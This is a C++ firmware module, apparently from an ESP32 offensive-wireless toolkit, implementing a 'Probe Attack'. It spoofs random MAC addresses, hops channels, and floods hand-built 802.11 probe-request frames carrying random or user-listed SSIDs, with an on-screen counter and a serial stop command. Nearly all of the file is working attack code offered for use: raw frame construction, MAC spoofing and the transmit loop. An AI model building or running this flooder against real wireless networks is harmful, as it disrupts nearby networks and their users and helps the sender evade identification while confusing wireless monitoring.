#pragma once
// Probe Attack - faithful port of V1 probeAttack(): floods probe-request frames
// with a random source MAC per probe and a hopping channel, SSID either random
// or from the SD custom list (config.txt CustomProbes=). Pixel-faithful run
// screen: red "Stop" bar at the bottom, "Probes attack running..." at y=37,
// "Probes sent: N" (label y=52, count y=67). Device-agnostic.
#include <Arduino.h>
#include <vector>
#include <cstring>
#include <esp_wifi.h>
#include "../../core/board.h"
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/wifi_bands.h"   // dual-band hop (5GHz on C5; 2.4-only elsewhere)
#include "../../core/storage.h"
#include "../../core/theme.h"
#include "../../core/wifi_raw.h"
#include "../../core/layout.h"     // responsive layout helpers (lay::px/body/title)

namespace evil {

class ProbeAttackModule : public Module {
 public:
  const char* name() const override { return "Probe Attack"; }
  uint32_t    caps() const override { return CAP_WIFI; }
  uint16_t    heapBudgetK() const override { return 16; }

  bool enter(Context& ctx) override {
    radio().acquire(Radio::WIFI);
    WiFi.mode(WIFI_MODE_STA);
    bands::ensureDualBand();   // let set_channel accept 5GHz on the C5 (no-op elsewhere)
    // V1 reads the custom list only AFTER the user chooses yes (not here).
    custom_.clear();
    state_ = ASK; sent_ = 0; chanIdx_ = 0; ssidIdx_ = 0;
    drawAsk(ctx);
    return true;
  }

  Tick loop(Context& ctx) override {
    if (stopReq_) return Tick::DONE;   // V1 serial stop_probe_attack: end the run
    if (state_ == ASK) {
      // BACK = safe escape to the menu (both answers START the attack, so BACK must not
      // answer "no" / fire an outward action; also unblocks StickS3, stuck here before).
      // SELECT=Yes(custom) reaches the nav floor; 'n'/RIGHT = No(default). Keyboard y/n +
      // LEFT/RIGHT stay as bonus.
      if (ctx.nav == Nav::BACK) return Tick::DONE;
      if (ctx.key == 'y' || ctx.nav == Nav::LEFT || ctx.nav == Nav::SELECT) {
        useCustom_ = true;  readCustomProbes(); state_ = RUN; drawRun(ctx);
      } else if (ctx.key == 'n' || ctx.nav == Nav::RIGHT) {
        useCustom_ = false; custom_.clear();     state_ = RUN; drawRun(ctx);
      }
      return Tick::CONTINUE;
    }
    // V1 stops only on KEY_ENTER (-> Nav::SELECT).
    if (ctx.nav == Nav::SELECT) return Tick::DONE;

    setRandomMacSta();   // V1 setRandomMAC_STA(): re-sets STA iface MAC + delay(50)
    nextChannel();
    String ssid = useCustom_ && !custom_.empty() ? custom_[ssidIdx_++ % custom_.size()]
                                                  : randomSSID(10 + (int)random(21));
    randomMac(sa_);
    txProbe(ssid);
    ++sent_;
    // V1 flashes the NeoPixel red on each probe sent (ledOn-gated, 30ms).
    boardLedBlink(255, 0, 0, 30);
    drawCount(ctx);      // V1 redraws the count every probe (first shown = 1)
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override { (void)ctx; radio().release(); }

  // V1 serial verb stop_probe_attack (ino ~4156). Reachable only while this module
  // is the active one (V2 one-module model: the kernel routes unrecognised serial
  // lines to the running module's onSerial). V1 sets isProbeAttackRunning=true at
  // the very start of probeAttack() - before the custom-probes popup - so whenever
  // this module is active the attack is "running"; the "No probe attack running."
  // branch only fired from the idle menu in V1 and is unreachable here. Match the
  // running-case output byte-for-byte and request the run to end via stopReq_.
  bool onSerial(const char* line) override {
    String a(line); a.trim();
    if (a == "stop_probe_attack") {
      Serial.println(F("-------------------"));
      Serial.println(F("Stopping probe attack..."));
      Serial.println(F("-------------------"));
      stopReq_ = true;
      return true;
    }
    return false;
  }

 private:
  enum State { ASK, RUN };

  // V1 sendProbeRequest(): all 6 frame MAC bytes random(0x00,0xFF)=0..254 (not a
  // locally-administered 0x02 OUI); used as both SA and BSSID. Not the iface MAC.
  void randomMac(uint8_t* m) { for (int i = 0; i < 6; ++i) m[i] = (uint8_t)random(0x00, 0xFF); }

  // V1 readCustomProbes("/evil/config/config.txt"): first "CustomProbes=a,b,c"
  // line only, split on ',' with NO trimming, then stop after that line.
  void readCustomProbes() {
    custom_.clear();
    storage().forEachLine("/evil/config/config.txt", [&](const String& l) {
      if (l.startsWith("CustomProbes=")) {
        String s = l.substring(13); int idx;
        while ((idx = s.indexOf(',')) >= 0) { custom_.push_back(s.substring(0, idx)); s = s.substring(idx + 1); }
        if (s.length()) custom_.push_back(s);
        return false;  // V1 break after the first CustomProbes= line
      }
      return true;
    });
  }

  // V1 setRandomMAC_STA(): random MAC on WIFI_IF_STA then delay(50). The 50ms
  // block is the throughput cap the V1 probe loop ran at, so it is load-bearing.
  void setRandomMacSta() {
    uint8_t m[6];
    for (int i = 0; i < 6; ++i) m[i] = (uint8_t)random(0, 256);
    m[0] &= 0xFE;  // unicast, so esp_wifi_set_mac accepts it
    esp_wifi_set_mac(WIFI_IF_STA, m);
    delay(50);
  }

  // V1 setNextWiFiChannel(): hop over this fixed set only (ch 12/13 per PR #122),
  // advancing one step before each probe so the first probe lands on ch 3.
  void nextChannel() {
#if defined(EVIL_DUALBAND)
    chan_ = bands::next(chan_);   // 2.4 + 5GHz sweep on the dual-band C5
#else
    static const uint8_t channels[] = {1, 3, 6, 9, 11, 12, 13};
    chanIdx_ = (uint8_t)((chanIdx_ + 1) % (sizeof(channels) / sizeof(channels[0])));
    chan_ = channels[chanIdx_];
#endif
    esp_wifi_set_channel(chan_, WIFI_SECOND_CHAN_NONE);
  }

  String randomSSID(int len) {
    static const char* cs = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz";
    int n = (int)strlen(cs); String s; s.reserve(len);
    for (int i = 0; i < len; ++i) s += cs[random(0, n)];
    return s;
  }

  void txProbe(const String& ssid) {
    uint8_t len = ssid.length() > 32 ? 32 : ssid.length();
    uint8_t pkt[26 + 2 + 32 + 12];
    int p = 0;
    pkt[p++] = 0x40; pkt[p++] = 0x00;            // probe request
    pkt[p++] = 0x00; pkt[p++] = 0x00;            // duration
    for (int i = 0; i < 6; ++i) pkt[p++] = 0xFF; // DA broadcast
    for (int i = 0; i < 6; ++i) pkt[p++] = sa_[i];
    for (int i = 0; i < 6; ++i) pkt[p++] = sa_[i]; // BSSID = source MAC (V1)
    pkt[p++] = 0x00; pkt[p++] = 0x00;            // seq
    pkt[p++] = 0x00; pkt[p++] = len;             // SSID element
    for (int i = 0; i < len; ++i) pkt[p++] = ssid[i];
    static const uint8_t rates[] = {0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c};
    memcpy(pkt + p, rates, sizeof(rates)); p += sizeof(rates);
    esp_wifi_80211_tx(WIFI_IF_STA, pkt, p, false);
  }

  void drawAsk(Context& ctx) {
    Display& d = ctx.display; int W = d.width(), H = d.height();
    d.clear(theme().menuBg);
    const char* msg = "Use custom probes?";
    int sx = (W - (int)strlen(msg) * lay::px(d, 9)) / 2; if (sx < 0) sx = 0;
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d)); d.text(sx, H / 2, msg);   // V1 menuTextUnFocusedColor
    // V1 confirmPopup draws no selection highlight and has no default choice.
    d.setText(color::Green, color::Black, lay::title(d)); d.text(lay::px(d, 60), lay::px(d, 110), "Y");
    d.setText(color::Red, color::Black, lay::title(d));   d.text(W - lay::px(d, 60), lay::px(d, 110), "N");
    d.flush();
  }

  void drawRun(Context& ctx) {
    Display& d = ctx.display; int W = d.width(), H = d.height();
    d.clear(theme().menuBg);
    d.fillRect(0, H - lay::px(d, 30), W, lay::px(d, 30), color::Red);                 // V1 literal TFT_RED stop bar
    d.setText(color::White, color::Red, lay::title(d)); d.text(W / 2 - lay::px(d, 24), H - lay::px(d, 20), "Stop");   // V1 literal
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));   // V1 menuTextUnFocusedColor
    d.text(0, lay::px(d, 37), "Probes attack running...");
    d.text(0, lay::px(d, 52), "Probes sent: ");
    d.flush();  // V1 paints no count here; the first number appears on probe #1
  }

  void drawCount(Context& ctx) {
    Display& d = ctx.display;
    d.fillRect(lay::px(d, 12), lay::px(d, 67), lay::px(d, 40), lay::px(d, 15), theme().menuBg);              // V1 erased with menuBackgroundColor
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));  // V1 menuTextUnFocusedColor
    char b[12]; snprintf(b, sizeof(b), "%lu", (unsigned long)sent_);
    d.text(lay::px(d, 12), lay::px(d, 67), b); d.flush();
  }

  State state_ = ASK;
  bool useCustom_ = false;
  std::vector<String> custom_;
  size_t ssidIdx_ = 0;
  uint8_t sa_[6]{};
  uint8_t chan_ = 1;
  uint8_t chanIdx_ = 0;
  uint32_t sent_ = 0;
  bool stopReq_ = false;   // set by onSerial(stop_probe_attack), consumed by loop()
};

}  // namespace evil
